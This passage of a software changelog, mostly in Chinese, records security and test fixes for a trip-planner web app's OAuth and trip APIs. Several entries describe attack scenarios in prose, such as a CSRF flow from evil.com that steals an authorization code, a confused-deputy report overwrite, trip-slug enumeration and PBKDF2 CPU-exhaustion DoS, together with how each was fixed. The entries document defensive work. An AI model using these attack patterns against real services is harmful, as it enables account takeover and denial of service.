   400 atomic（無一被改）；不同 day_id 同 sort_order 允許。

剩餘 deferred 不收的 finding：
- **SEC-2**（4-caller requireFavoriteActor permission-ordering refactor）— 大
  幅 cross-callsite 改動，需獨立 design session 而非 surgical 修法；推到後續
  專案週期。
- T-1/T-3/T-4/T-6/T-7：低 ROI（pre-existing coverage / frontend infra-only /
  cosmetic test lint）。

Verified: 750/750 API integration pass（前 732，+18）+ tsc clean。

## [2.33.103] - 2026-05-25

**Round 52 — /review batch 7: SEC-7 OAuth endpoints per-IP rate-limit（PBKDF2 amp DoS）**

`oauth/token.ts` + `oauth/revoke.ts` confidential client_secret 驗證走 PBKDF2
(100k iter ~50ms CPU)。Attacker 同一 client_id 反覆送 wrong secret，原本
per-client_id bucket 擋在 100/min 但前 100 個已經燒 ~5s CPU；若 attacker
concurrent 數百 request → CF Worker CPU 配額爆。

Fix：在 client lookup + PBKDF2 verify 前，加 per-IP rate-limit（50/min/IP，
5min lockout）。新 `RATE_LIMITS.OAUTH_TOKEN_PER_IP` preset。Bucket key prefix
`oauth-token:ip:<IP>` 與 `oauth-revoke:ip:<IP>` 分開。8 個 source-grep
regression test。

Verified: 732/732 API integration pass + 8/8 SEC-7 unit pass + tsc clean。

## [2.33.102] - 2026-05-25

**Round 51 — /review batch 6: CR-7 health-check atomic write + CR-8 confused-deputy hook linkage**

1. **CR-7 `trips/[id]/health-check.ts` 3-step write 收成 2-step**：之前流程是 (1) UPSERT
   trip_health_reports request_id=NULL → (2) INSERT trip_requests RETURNING id →
   (3) UPDATE trip_health_reports SET request_id。Step 2/3 之間失敗會留下 orphan
   pending report 卡在 'pending'，30s 內 user 觸發新一輪也會被既有 row 擋住。
   Reorder 為 INSERT request 先拿 id → UPSERT report 一發到位帶 request_id。
   沒 UPDATE 步驟。

2. **CR-8 `requests/[id]/index.ts` health-check hook confused-deputy fix**：之前
   hook 單靠 `message.startsWith('[AI 健檢]')` 判 health-check request。任何 user
   chat 打 `[AI 健檢] hello` 就能誘騙 admin/service PATCH 觸發
   `applyHealthCheckCompletion` → UPSERT trip_health_reports 覆蓋該 trip 的
   report。改用 `trip_health_reports.request_id = ?` linkage 驗證
   （POST /trips/:id/health-check 唯一寫入點）。Hook 只在 linkage row 存在時
   觸發。6 個 source-grep regression test。

Verified: 732/732 API integration pass + 21/21 health-check unit pass。

## [2.33.101] - 2026-05-25

**Round 50 — /review batch 5: CR-6 sha256Base64 unsound cast + CR-9 oauth/token rate-limit DB write amp**

## [2.33.100] - 2026-05-25

**Round 49 — /review batch 4: 3 個 MEDIUM finding**

1. **CR-5 `poi-favorites/[id].ts` V2-user DELETE audit log**: always log (was companion only)
2. **SEC-8 service-token email = ADMIN_EMAIL forge fix**: 永遠 `service:${id}` sentinel
3. **SEC-6 DEV_MOCK_EMAIL allowlist guard**: deny-list → allowlist fail-closed

Verified: 731/731 API integration pass。

## [2.33.99] - 2026-05-25

**Round 48 — /review batch 3: 2 個 MEDIUM security findings**

1. **SEC-5 reports.ts trip-id enumeration oracle**: rate-limit bump 移到 tripExists
   之前 + 不存在 silently 回 201。Attacker 仍受 200/24h IP quota 但無法用 200
   vs 404 區別 enum published trip slugs（易猜 lowercase user-chosen slug）。
2. **SEC-9 email.ts TRIPLINE_API_URL SSRF / config-tamper guard**: inline allowlist
   `https://` scheme + hostname `.ts.net` Tailscale funnel 或 dev localhost。
   Attacker 改 TRIPLINE_API_URL → TRIPLINE_API_SECRET 跟著洩漏 → reject upfront。
   Helper `assertTriplineApiUrlSafe()` 在 `_utils.ts` 供 reuse。

Verified: 731/731 API integration pass。


## [2.33.98] - 2026-05-25

**Round 47 — /review batch 2: 2 個 HIGH security findings**

**SECURITY**

1. **`functions/api/oauth/callback/google.ts:117` email merge guard**（HIGH）：
   之前若 user 先用 local password signup 同 email，再用 Google login 走 else 分
   支 INSERT INTO users 撞 UNIQUE constraint → 500。修：先 SELECT users by
   email，若已驗證 → link Google identity 到 existing user；若未驗證 →
   `OAUTH_EMAIL_CONFLICT` 409 拒絕 (防 squat)。
   另：new account creation 路徑強制 `email_verified=true` (anti-squat 額外層)。

2. **`functions/api/permissions.ts:191` email-verified guard for Branch A**（HIGH）：
   之前 owner 邀請已 signup 但未驗證的 attacker email → 直接 INSERT trip_permissions
   給未驗證 attacker。修：要求 invitedUser.email_verified_at IS NOT NULL；
   unverified user fall back 到 Branch B (invitation token route)，user 點 email
   link 才證明 mailbox 所有權。

**Verified**

- 731/731 API integration test pass
- oauth-callback-google 7/7 pass

**Deferred to v2.33.99**

- **SEC-2 requireFavoriteActor permission ordering**：companion_request_actions
  INSERT 應在 ownership check 後而非前。需要 refactor 4 個 caller signature +
  test 同步更新 — non-surgical，留 dedicated PR。
- 9 MEDIUM findings + 10 test coverage gap 待 v2.33.99-101 batches。

## [2.33.97] - 2026-05-25

**Round 46 — /review batch 1: 5 個 HIGH security/correctness fix**

3 個 specialist agent (code-reviewer / security-auditor / test-engineer) 平行
audit 全 repo → 28 個 finding。本批 ship 最 critical 5 個 HIGH。

**SECURITY**

1. **`functions/api/oauth/token.ts` cascade revoke ordering**（HIGH）：
   `client_id !== clientId` check 移到 `consumed` cascade 之前。原順序讓任意
   registered client B 提交 client A 的 leaked-once refresh_token / auth code
   即觸發 victim grantId family revoke = permanent DoS handle。
   修 refresh_token grant + auth_code grant 兩處。

2. **`functions/api/_middleware.ts:184` CSRF gate for `/api/oauth/consent`**
   （HIGH）：之前 `startsWith('/api/oauth/')` 一律 skip CSRF。`/api/oauth/consent`
   是 session-cookie 認證 browser form POST，SameSite=Lax 對 top-level
   navigation form submit 仍允許。攻擊者從 evil.com 觸發 top-level POST
   /api/oauth/consent 用 victim session 對 attacker_client 點 allow → 取得
   authorization_code = account takeover。改 `pathname !== '/api/oauth/consent'`
   排除即可走 CSRF gate。

**CORRECTNESS**

3. **`functions/api/poi-favorites/[id]/add-to-trip.ts:208-217` 拆 `last_insert_rowid()`
   cross-statement**（HIGH）：D1 batch 沒文檔保證 batched prepared statement
   間的 `last_insert_rowid()` connection-scoped 拿到正確 id。Future D1
   pipeline / serialise 改變後可能 FK 接錯 row → silent corruption。
   改 INSERT RETURNING id → explicit bind to trip_entry_pois。Trade-off:
   trip_entries commit 後 trip_entry_pois INSERT 失敗 → entry orphan（可重新
   attach；非 data loss）。

4. **`functions/api/trips/[id]/entries/batch.ts` sort_order UNIQUE invariant
   validation**（HIGH）：客端 misbehave 送同 (day_id, sort_order) duplicate
   兩筆 UPDATE 都 commit → timeline order 非 deterministic silently corrupt。
   Reject upfront with DATA_VALIDATION 而非靠 DDL UNIQUE（暫態衝突需）。

5. **`functions/api/trips/[id]/entries/[eid].ts:30` requireAuth → requireTripReadAccess**
   （HIGH）：sibling endpoint contract drift — `days.ts` `/segments/index.ts`
   `/[id].ts` 全走 `requireTripReadAccess`（published trip 允許 anon），
   `entries/[eid].ts` GET 走 `requireAuth` → 同 trip 經 `/days/:num` anon
   可讀，但 `/entries/:eid` 直連 anon 401。修對齊。Tests 更新 401 → 403
   non-published case。

**Verified**

- `npm test` → 2665/2665 unit pass
- `npm run test:api` → 731/731 integration pass
- `tsc --noEmit` clean

**Next batch**（v2.33.98 plan）

- 5 個 HIGH security 剩：SEC-1 oauth/callback/google email merge gap +
  SEC-2 requireFavoriteActor permission ordering + SEC-3 permissions.ts
  email-verified guard
- 9 個 MEDIUM finding
- 10 個 test coverage gap

## [2.33.95] - 2026-05-24

**Round 44 — /simplify EFF-2 middleware body scan skip for JSON**

`functions/api/_middleware.ts:286` 對 POST/PUT/PATCH JSON content-type request
skip 整 body TextDecoder + detectGarbledText scan：
- UTF-8 validity 由 handler 的 JSON.parse 自帶 fail-safe
- 亂碼偵測由 handler 對 user-facing 欄位各自 detectGarbledText
- 非 JSON body 仍跑 middleware scan

每次 mutating JSON request 省 ~0.5-2ms CPU + body buffer alloc。

Verified: 731/731 API integration test pass。

(完整 /simplify 16/19 finding 狀態見 v2.33.94 CHANGELOG entry merged via PR #783)

## [2.33.93] - 2026-05-24

**Round 42 — /simplify deferred batch 1（5 個 surgical quality fix）**

v2.33.91 deferred findings ship 第一批。

**REUSE**

- `src/pages/EditTripPage.tsx:1469` 重用 `daysBetween()` + `shiftDateByDays()`
  helpers（同檔已存在），shift-modal preview 拔掉 inline ms 數學。

**QUALITY**

- `src/pages/ChatPage.tsx:883,905` rowClass 雙 ternary 抽 `byRole<A,O,U>(a,o,u)`
  + 採用 `clsx`（其他 component 已用）。
- `src/pages/EditTripPage.tsx:687-688` `titleEdited` + `titleHintDismissed` 兩個
  bool 唯一 consumer 是 line 944 OR；合一為 `titleHintHidden`。
- `src/components/trip/TimelineRail.tsx:675` 拔掉純 event-stop wrapper `<div>`，
  `onClick={e.stopPropagation()}` 搬上 `StopPoiChoiceCard` 的 `<article>`。

**Verified**

- 2665/2665 test pass
- tsc clean

**Skipped (not surgical, larger refactor needed)**

- REUSE-4 oauth `errorResponse(code, msg, status)` → AppError 需 8 個 new codes
  入 ERROR_MESSAGES + 模板字串重構，不是 surgical fix

## [2.33.92] - 2026-05-24

**Round 41 hotfix — `normalizeEmail()` 補回 `.trim()`**

v2.33.91 把 6 處 `(email).trim().toLowerCase()` 替換成 `normalizeEmail()` 時，
canonical helper 只做 NFKC + toLowerCase，**沒做 trim** → 帶前後空白的 email
input（複製貼上 / Gmail trailing space）不再對齊 stored value → potential
auth bypass / lookup miss。CI catch on `oauth-verify.test.ts:278` lowercase+trim test。

**FIX**

- `src/server/email-utils.ts:26` — `email.normalize('NFKC').toLowerCase()` →
  `email.trim().normalize('NFKC').toLowerCase()`

Trim 屬於 email 比對 semantic 的一部分，集中在 helper 是正確的 SoT。
v2.33.91 已經把全部 callsites 統一走 helper，所以這一行 fix 一次全收。

**Verified**

- `npm test` → 2665/2665 pass（includes the failing CI test）
- `tsc --noEmit` → clean

## [2.33.91] - 2026-05-24

**Round 40 — /simplify 整 repo 全掃 7 個高 ROI 修法**

3 個 agent 平行 audit (reuse / quality / efficiency) → 21 個 finding → ship 7 個
high-confidence surgical fix。

**REUSE / CORRECTNESS**

1. **`normalizeEmail()` 取代 `.trim().toLowerCase()`**（4 個 OAuth + invitations
   + permissions.ts 共 6 處）— canonical NFKC 正規化。修 latent Unicode email
   bug：寫 (signup) vs 讀 (login/invitation) 不一致時 attacker 可用 full-width
   `＠` 或 Turkish I/i 走 enum side-channel。同 issue 也讓 permissions.ts:258
   寫入 invited_email lookup 不對齊 middleware 標準化結果。
2. **`functions/api/admin/cache-cleanup.ts:17`** 用 `json()` helper 取代手寫
   `new Response(JSON.stringify(...), {...})`。
3. **`src/components/trip/TravelPillDialog.tsx:170`** 移除 duplicate `TravelMode`
   type 宣告，從 `src/lib/travelMode.ts` 真正 single source import + re-export
   backward-compat。

**DEAD CODE**

4. **Delete `parseTimeRange()`** in `src/lib/timelineUtils.ts:25` — v2.29.0
   `trip_entries.time` DROPPED 後死碼，已被 `parseEntryTime(entry)` 取代。
   `tests/unit/timelineUtils.test.ts` 6 個 parseTimeRange test 同步刪。

**EFFICIENCY**

5. **`scripts/daily-report.js:204`** N+1 fetch loop → Promise.all。20 個 published
   trip 從 ~20s 串接 → ~1s 平行。
6. **`scripts/google-poi-refresh-30d.ts:60`** sequential 50×1.5s sleep
   (~75s wall clock) → batched Promise.allSettled (BATCH_SIZE=4 + per-batch sleep)
   ~3 req/s effective rate 對齊 Google 軟限，wall clock ~18-20s。
   `firstCall` 變數簡化成 `isFirstBatch` constant；401 detection 仍生效
   (autoplan T15 regression coverage updated)。

**Verified**

- `npm test` → 2665/2665 pass
- `tsc --noEmit` → clean
- Regression test `round8c-scripts-polish.test.ts` 更新為 v2.33.91 結構

**Deferred (out of scope per /simplify rules)**

- `_middleware.ts` body double-read (hot path, risky semantics)
- `requireTripReadAccess` 合 1 query (cross-cutting refactor)
- `useTrip` + segments 平行 fetch (React context restructure)
- `api_logs` 4xx cap (behavior change needs decision)
- 237 個 stale `// v2.X` historical comments (主觀大 diff)
- `assembleDay` 6-param → object (內部 refactor，blast radius 大)

## [2.33.90] - 2026-05-24

**Round 39 — ocean residual final cleanup（v2.33.88 follow-up）**

v2.33.88 mass rename 後 investigate 找出 4 個 stale residual。本版全清：

**A. Broken doc path**

- `src/lib/mapHelpers.ts:5` 註解寫 `docs/code-review/round-11-oceanmap-split.md` →
  v2.33.88 已 rename 為 `round-11-tp-map-split.md` → 改成新路徑

**B. Stale "Ocean theme/design" 註解 → Terracotta**

THEME_COLORS 早 v2.31 切 Terracotta `#D97848`，但註解仍寫 Ocean。改 6 處：
- `css/tokens.css:444` "Ocean primary hero" → "Terracotta primary hero"
- `css/tokens.css:510` "Ocean design wrapper" → "Terracotta design wrapper"
- `css/tokens.css:533` "Ocean Shell" → "Terracotta Shell"
- `src/components/trip/DaySection.tsx` "Ocean design / Ocean hero card" → "Terracotta ..."
- `src/components/trip/ThemeArt.tsx` "Ocean theme" → "Terracotta theme"

**C. `use-dark-mode.test.js` 整檔 OCEAN_COLORS → THEME_COLORS**

之前 test 用本地 `OCEAN_COLORS = {light:'#0077B6', dark:'#0D1B2A'}` 藍但 source
是 Terracotta 橘 `#D97848`/`#1A140F` → test 用自己常數所以假性 green，沒驗 source。
改用 `THEME_COLORS` 對齊 source。test descriptions 也對齊 Terracotta。

**D. PoiCardTone `'ocean'` → `'blue'`**

`PoiCardTone = 'warm' | 'cool' | 'ocean' | 'amber'` 中 `'ocean'` 是色調 palette
名（非 prefix），改 `'blue'` 對齊其他 tone 都是色名語意。共 7 處：
- `src/lib/poiSearchHelpers.ts` type + 2 callsite
- `src/pages/ChangePoiPage.tsx` `[data-tone="blue"]` CSS attr selector
- `src/pages/AddStopPage.tsx` `[data-tone="blue"]` CSS attr selector
- `tests/unit/poi-search-helpers.test.ts` 2 assertions

**Verified**

- 0 instances of `ocean` / `Ocean` in `src/` `functions/` `css/` `migrations/`
- `npm test` → 2671/2671 pass
- `tsc --noEmit` → clean

**Not changed (per investigation 建議)**

- `scripts/logs/daily-check/*.json` — historical Sentry incident reports (frozen)
- `docs/code-review/round-*.md` — historical review docs

## [2.33.89] - 2026-05-24

**Round 38 EMERGENCY — wrangler.toml D1 binding 套用範圍 fix（prod login 全壞 root cause）**

`/land-and-deploy` canary 抓到 v2.33.87 後 prod login 仍 500，wrangler tail 顯示：

```
TypeError: Cannot read properties of undefined (reading 'prepare')
```

`context.env.DB` 在 prod undefined。先以為 dashboard binding 缺失，PATCH CF API
寫 production.d1_databases 雖回 success 但 wrangler.toml 在後續 deploy 仍把它
覆寫回 null。

**Root cause**: CF Pages wrangler.toml 慣例 — 頂層 `[[d1_databases]]` 只套用
**preview environment**，production 須明示 `[[env.production.d1_databases]]`。
v2.33.60 round 14 把 vars 寫進 `[env.production.vars]` 時忘記同步搬 D1 binding。
頂層 binding 變成 preview-only，production 沒有 binding → env.DB undefined。

**Production impact**:
- 多週時間（從 round 14 deploy 起）prod 所有 /api/oauth/* /api/my-trips
  500 with TypeError
- v2.33.84 解 EADDRNOTAVAIL 後 api_logs 才能信賴，v2.33.87 PBKDF2 fix 後
  wrangler tail 才看到真實 TypeError, v2.33.89 終於修對 root cause

**FIX**

```diff
- [[d1_databases]]
+ [[env.production.d1_databases]]
  binding = "DB"
  database_name = "trip-planner-db"
  database_id = "d61c42d5-8083-4e18-9b6c-70e133e37322"
```

**Verification path**:
1. Merge → CF Pages auto-deploy
2. curl /api/oauth/login should return 401 (not 500)
3. wrangler tail 應該不再有 TypeError

## [2.33.88] - 2026-05-24

**Round 37 — `ocean-*` → `tp-*` prefix mass rename**

歷史 `.ocean-*` CSS prefix 跟 Terracotta accent palette 名稱不符是早期 ship 殘留。
User 拍板移除歷史包袱，全 codebase 改 `tp-` prefix 對齊新 component 命名規範。

**RENAME**

- **44 CSS classes**: `.ocean-{shell,page,hero,hero-title,hero-sub,hero-chip,hero-chip-muted,
  hero-chips,hero-chips-left,day,stop,from,to,rail,rail-body,rail-caret,rail-content,
  rail-dot,rail-expand,rail-eyebrow,rail-grip,rail-head,rail-header,rail-icon,rail-item,
  rail-line,rail-meta,rail-name,rail-row-wrap,rail-sub,rail-sub-sep,rail-sub-star,
  rail-sub-time,rail-sub-type,rail-time,side-card,side-card-header,side-card-title,
  overflow-menu,overflow-item,overflow-divider,flight-card,bottom-nav,bottom-nav-btn,
  map-container}` → `.tp-*`
- **Component**: `OceanMap` → `TpMap` + `OceanMapMode` → `TpMapMode` +
  `OceanMapProps` → `TpMapProps` + file `OceanMap.tsx` → `TpMap.tsx`
- **Test files**: `tests/unit/ocean-map-*.test.ts*` → `tp-map-*` (5 files)
- **Docs**: `docs/code-review/round-11-oceanmap-split.md` → `round-11-tp-map-split.md`,
  `docs/design-sessions/2026-05-24-oceanmap-split/` → `2026-05-24-tp-map-split/`

**Not renamed (legitimate non-prefix usage)**

- `PoiCardTone = 'ocean'` — color tone value（同 `'warm'`/`'cool'`/`'amber'` 一組
  palette name），非 prefix
- `data-tone="ocean"` HTML attribute — 同上
- `round-14-infra.test.ts` 「舊 ocean blue」comment — 歷史說明，非實際 ref

**Verified**

- 0 instances of `.ocean-*` CSS class remaining
- 0 instances of `OceanMap` / `oceanMap*` identifier remaining
- `npm test` → 2671/2671 pass
- `tsc --noEmit` → clean

## [2.33.87] - 2026-05-24

**Round 36 EMERGENCY — PBKDF2 600k iter 超 CF Workers 100k 限制，prod login 全 500**

`/land-and-deploy` canary 階段 curl prod `/api/oauth/login` 拿到 500 errors。查
`api_logs` 表發現 prod 真正 error message：

```
Pbkdf2 failed: iteration counts above 100000 are not supported (requested 600000)
```

CF Workers Web Crypto PBKDF2 hardcoded max **100k iterations**。v2.33.58
round 12 H3 把 ITERATIONS 從 100k 升 600k 對齊 OWASP 2023，當時 comment
self-warn「若 deploy 後突增 → revert 改 300k 或回 100k」但漏掉 deploy 後沒
驗證 prod login。CI port exhaustion 噪音蓋住沒人發現。

**Prod impact**: 自 v2.33.58 部署起所有 user login 直接 500（含 admin 自己），
僅 anonymous read endpoints 可用。

**FIX**

- `src/server/password.ts` — `ITERATIONS = 600_000` → `100_000`
- `functions/api/oauth/login.ts` — `TIMING_PROBE_HASH` iter `600000` → `100000`
- `tests/unit/round-12-server-security.test.ts` — assertion 對齊新 ITERATIONS
- Comments + example doc string update

**Data side effect**: 任何 stored hash 是 `pbkdf2$600000$...` 的 user 將
**無法 verify 密碼**（CF reject 600k），需走 forgot-password reset。Self-describing
hash format 讓新 hash 寫 100k 後可正常 verify。

**RUNBOOK followup needed**: 升 PBKDF2 以上 cost factor 需切 Argon2id（CF
Workers 暫無 native 支援，需 polyfill）— defer。

## [2.33.86] - 2026-05-24

**Round 35 — round-14c-residuals stale regression follow-up**

v2.33.81 改 `public/_headers` Sentry CSP comment 從「Sentry dashboard 取得」
指令文字 → DSN ↔ CSP URL pattern 公式（hardcode 真 endpoint 後不需指令）。
忘記同步更新 `tests/unit/round-14c-residuals.test.ts` regression assertion
還 match `/Sentry dashboard/` + `/取得/` → CI fail。

**FIX**

- `tests/unit/round-14c-residuals.test.ts` — assertion 改 `/Sentry CSP/` + `/DSN/`
  對齊 v2.33.81 comment 結構。

## [2.33.85] - 2026-05-24

**Round 34 — 修 v2.33.84 暴露的 27 pre-existing real bugs**

v2.33.84 解 EADDRNOTAVAIL 後，27 個 fail 暴露出來。逐個 fix：

**Production bug (1 個)**

- `functions/api/trips/[id]/health-check.ts:181,254` — INSERT trip_health_reports
  寫 `auth.email` 到 `user_id` 欄位（FK to users.id）。Migration 0069 加 FK 後
  此 INSERT FK-fail。改 `auth.userId`。**這是真實 prod bug**（health-check
  POST 在 prod 也會 FK-fail），不只 test 問題。

**Stale test expectations (5 個)**

- `tests/api/oauth-verify.test.ts` — v2.33.59 round 13 H2 改 `context.waitUntil`
  background send + 200 generic anti-enum。原 5 test 仍期 500 / sync send。
  更新：`waitUntil` collect promises + `await Promise.all` + expect 200。
- `tests/api/oauth-forgot-password.test.ts` — 同 send-verification pattern，1 test。
- `tests/api/jwt-module.test.ts` — v2.33.58 round 12 I2 加固 exp 嚴格拒（不放寬
  60s skew）。原 test 期 within-skew pass。改 expect rejects /expired/。
- `tests/api/middleware.test.ts` — v2.33.62 round 14c 把 Pages preview origin
  gate on `env.ENVIRONMENT === 'preview'`。原 test 用 baseEnv 沒 set。補 ENVIRONMENT。
- `tests/api/oauth-authorize.test.ts` — handler enforces PKCE per OAuth 2.1
  baseline。5 test buildUrl 缺 code_challenge/method，補上。

**Test infrastructure mismatches (7 個)**

- `tests/api/segments-get.integration.test.ts` — `seedTrip` 預設 published=1，
  anonymous read allowed → 401/403 test fail。改 published=0。401 改 403
  對齊 v2.33.41 `requireTripReadAccess` 統一 PERM_DENIED 設計。
- `tests/api/oauth-reset-password.test.ts` 2 個 — handler 跑 IP rate-limit 在前，
  mock DB `vi.fn()` 返 undefined → undefined.bind() crash。補 makeStmt-returning
  prepare stub。
- `tests/api/account-connected-apps.test.ts` — handler 用 `DB.batch()` atomic
  delete，mock 缺 batch method。補 vi.fn().mockResolvedValue stub。
- `tests/api/oauth-token.test.ts` 2 個 — handler 用 `revokeByGrantId` SQL
  `DELETE FROM oauth_models WHERE name IN (...) AND json_extract(payload, ?) = ?`
  （v2.33.58 round 12 加 name IN allowlist）。原 test substring 期
  `DELETE...WHERE json_extract` 緊鄰，現實 SQL 中間有 `name IN` clause。改用
  雙 substring check (`DELETE FROM oauth_models` + `json_extract(payload`)。

**Final state**:

| Metric | Before v2.33.84 | After v2.33.84 | After v2.33.85 |
|--------|-----------------|----------------|----------------|
| Test files passed | 48 | 60 | **70/70** |
| Tests passed | 583-639 | 704 | **731/731** |
| Tests failed | 27-48 | 27 | **0** |
| EADDRNOTAVAIL | 25+ | 0 | **0** |
| Skipped | 65 | 0 | **0** |

**100% deterministic green test suite**。CI retry 從此可移除。

## [2.33.84] - 2026-05-24

**Round 33 — EADDRNOTAVAIL port exhaustion 真正 root cause + fix**

Round 32 推測「per-test fetch socket churn」是錯的。深調發現真正 root cause：

**Diagnosis**:
1. `tests/api/setup.ts` 用 `let _mf` module-level singleton。Vitest 4 即使
   `isolate: false` 仍會 per-file re-evaluate module → `_mf = null` 重置
2. **36 個 test file 在 `afterAll(disposeMiniflare)` → 每檔結束 dispose
   singleton → 下一檔 createTestDb 再 new Miniflare**（author 設計意圖 vs
   實際行為矛盾）
3. 每 new Miniflare spawn workerd child process + 內部 HTTP server
   → 累積 35+ workerd 同時跑 → ephemeral port (49152-65535) 耗盡
4. 觸發 EADDRNOTAVAIL 隨機 fail 20-30 個 test（隨機 port noise）

**Verification** (via `globalThis.__mfInstances` counter):
- Before: 35 Miniflare instances created per test run
- After: 1 instance (true singleton across all test files)

**Fix**:
- `tests/api/setup.ts` singleton 改 `globalThis` cache（跨 module re-eval 維持）
- `disposeMiniflare()` 改 no-op（per-file dispose 是 anti-pattern；process exit
  自然清理 workerd）
- `vitest.config.api.mts`:
  - `pool: 'forks' + maxWorkers: 1 + fileParallelism: false` 強制單 worker
  - `isolate: false` 讓 module 真共用

**Measured impact**:

| Metric | Before | After | Delta |
|--------|--------|-------|-------|
| Miniflare instances | 35 | 1 | -34 |
| EADDRNOTAVAIL errors | 25+ | 0 | -100% |
| Test files failed | 22 | 10 | -12 |
| Tests passed | 583-639 | 704 | +65-121 |
| Tests skipped (setup error) | 65 | 0 | -65 |
| Tests failed | 27-48 | 27 | stable |

剩 27 個 fail 是 **pre-existing real bugs**（assertion-level，非 port noise）：
- account-connected-apps DELETE (1)
- health-check.integration (6)
- jwt-module clock-skew (1)
- middleware preview origin (1)
- oauth-authorize redirect (5)
- oauth-forgot-password (1)
- oauth-reset-password validation (2)
- oauth-token replay/refresh (2)
- oauth-verify send-verification (5)
- segments-get auth (2)

這些屬獨立 Round 待修，**不是本 fix 引入**。CI retry 之前蓋過、port noise 也蓋過。

## [2.33.83] - 2026-05-24

**Round 32 — Path A 完整嘗試 + 結論：port exhaustion 非 isolation 問題**

繼 v2.33.82 prerequisite work（19 個 fake timer cleanup）後完成完整 Path A：
- 重構 1 個 module-level mock conflict file
- 啟用 `isolate: false + singleFork: true`
- 實測：21 file fail（baseline 22）+ 28 test fail（baseline 27）— **same as baseline**

**結論**：EADDRNOTAVAIL **不是 Miniflare instance 過多造成**，而是 **per-test
fetch() round-trip 在 Miniflare 內部 HTTP layer 累 socket TIME_WAIT**。`isolate: false`
讓 singleton 真正生效 ≠ 解 socket churn。Path A 不可行。

**FIX**

- `tests/api/invitations-accept.test.ts` 重構：top-level `vi.mock('_session')` →
  scoped `beforeEach` 內 `vi.doMock` + dynamic import SUT + dynamic import AppError。
  即使不開 isolate: false，這是 test hygiene 改善（無 module-level 全域污染風險）。

**REVERTED**

- `vitest.config.api.mts` `isolate: false + pool=forks + singleFork=true` — 確認
  對 port exhaustion 無實際助益，反而留下 future devs vi.mock 全域污染 footgun。

**Path A retrospective written**：root cause 是 architecture-level（每 test
HTTP round-trip 走 Miniflare），要解需 rewrite handler 直接 call（無 HTTP），
工作量 → 數十小時 vs CI retry 已 cover，不做。

## [2.33.82] - 2026-05-24

**Round 31 — 19 個 fake timer test files 加 afterEach cleanup**

Path A attempt (Vitest `isolate: false` 解 Miniflare port exhaustion) 過程
audit 出 19 個 fake timer test 缺 `useRealTimers()` cleanup — 即使不開
`isolate: false`，這也是 test hygiene 該補。

**FIX**

19 個 tests/api/*.test.ts 統一 pattern：
```ts
import { ..., afterEach } from 'vitest';
beforeEach(() => { vi.useFakeTimers(); vi.setSystemTime(...); });
afterEach(() => { vi.useRealTimers(); });
```

Files: account-sessions / account-connected-apps / dev-apps / dev-apps-detail /
email-module / invitations-get / invitations-accept / oauth-authorize /
oauth-login-google / oauth-reset-password / oauth-revoke / oauth-consent /
oauth-userinfo / oauth-login / oauth-verify / oauth-forgot-password /
oauth-signup / oauth-token / session-helper

**ATTEMPTED but reverted**

- `isolate: false + singleFork: true` 想讓 setup.ts Miniflare singleton 真正
  共用。實測 baseline 27 fail → 48 fail（worse）。Root cause 是 module-level
  `vi.mock(...)` 在 4 個 file（oauth-callback-google / invitations-accept /
  segments-patch / recompute-travel-segments）spillover 到其他 test，破壞
  module isolation。重構成 per-test mock 工作量 vs ROI 不划算，deferred。

**Net effect**: test cleanup 改善，port exhaustion 接受現況（CI retry 已 cover）。

## [2.33.81] - 2026-05-24

**Round 30 — Sentry CSP report endpoint 真實 URL 取代 PLACEHOLDER**

v2.33.62 加 CSP `Report-To` header 但 endpoint URL 留 PLACEHOLDER（不知具體
endpoint 時 browser silent no-op）。本版從 VITE_SENTRY_DSN 拼出真實 endpoint：

**FIX**

- `public/_headers` `Report-To` header URL: PLACEHOLDER → 真 Sentry CSP ingest
  endpoint。From DSN 拆解 host + project_id + key，per Sentry CSP URL pattern。
- 註解 update — 移除 "SENTRY_CSP_ENDPOINT 變數後 rebuild" 過時指令，加 DSN ↔ CSP
  endpoint mapping 公式。

**VERIFIED**

- DSN 結構驗證：`https://<key>@<host>/<project_id>` ↔ CSP `https://<host>/api/<project_id>/security/?sentry_key=<key>`
- prod 部署後 violation report 應送進 Sentry dashboard → Issues → Security

## [2.33.80] - 2026-05-24

**Round 29 — Dependabot auto-merge workflow**

啟用 dependabot 安全 + patch/minor 更新自動 merge。手動 merge 5 個 deps PR/週
是 toil。Security update（alert-state=fixed）不卡 review queue。

**NEW**

- `.github/workflows/dependabot-auto-merge.yml`:
  - trigger: pull_request opened/sync/reopened/ready_for_review
  - filter: `github.actor == 'dependabot[bot]'`
  - 條件：semver-patch / semver-minor / alert-state=fixed → `gh pr merge --auto --squash`
  - major version bump 留人工 review
  - action SHA pin per OpenSSF (`actions/checkout@v4` + `dependabot/fetch-metadata@v2.4.0`)

**REPO CONFIG**

- Enabled `allow_auto_merge: true` via `gh api -X PATCH /repos/raychiutw/trip-planner`
- `can_approve_pull_request_reviews: false` 不變（master 無 branch protection 不需 approve）

**Why**: dependabot.yml 已限 vite/tailwind major 不 PR + groups 抑制 flood；
剩 minor/patch 風險低 + security update 應立即 merge。

## [2.33.79] - 2026-05-24

**Round 28 — npm audit fix (1 moderate CVE 清掉)**

`brace-expansion 5.0.2-5.0.5` GHSA-jxxr-4gwj-5jf2 (Large numeric range
defeats DoS protection, moderate) via glob transitive。`npm audit fix`
跑完 730 packages → 0 vulnerability。

**FIX**

- `package-lock.json` — bump brace-expansion 透過 npm audit fix

**VERIFIED**

- `npm audit` → found 0 vulnerabilities

**ATTEMPTED but reverted**

- vitest.config.api.mts `pool: 'forks' + singleFork: true` 想解 Miniflare
  port exhaustion (EADDRNOTAVAIL)。實測 baseline 28 failed → 36 failed，
  反向結果，revert。Root cause 是 Vitest 4 per-file module isolation 使
  setup.ts 的 module-level singleton 失效；要解需設 `isolate: false`，
  但 cross-test state leak 風險過高，deferred。

## [2.33.78] - 2026-05-24

**Final Loop summary — Rounds 1-27 retro**

`/loop Loop review 全部程式碼 全部修正` 完整 sweep 結束。

**NEW**

- `docs/code-review/round-final-loop-summary.md` — 27-round retro
  - 4 phase breakdown (foundation → architecture → deferred deep-dive → final cleanup)
  - Metrics delta: +312 test、-24% test runtime、-3 HIGH CVE、-5 doc drift
  - Lessons learned + open items (intentional defers)

Master clean at v2.33.78。

## [2.33.77] - 2026-05-24

**Round 27 — 刪掉 dead source-grep test**

Round 15 finding follow-up: `tests/unit/migration-0033-add-user-id-columns.test.ts`
test 3 個表 (saved_pois / trip_permissions / trip_ideas) 加 user_id 的 SQL 結構。
其中 2/3 表已 DROP（saved_pois v2.29.1、trip_ideas v2.21.0）。Test 只讀
historical migration file regex，沒 regression value，pure 歷史 documentation。

**DELETE**

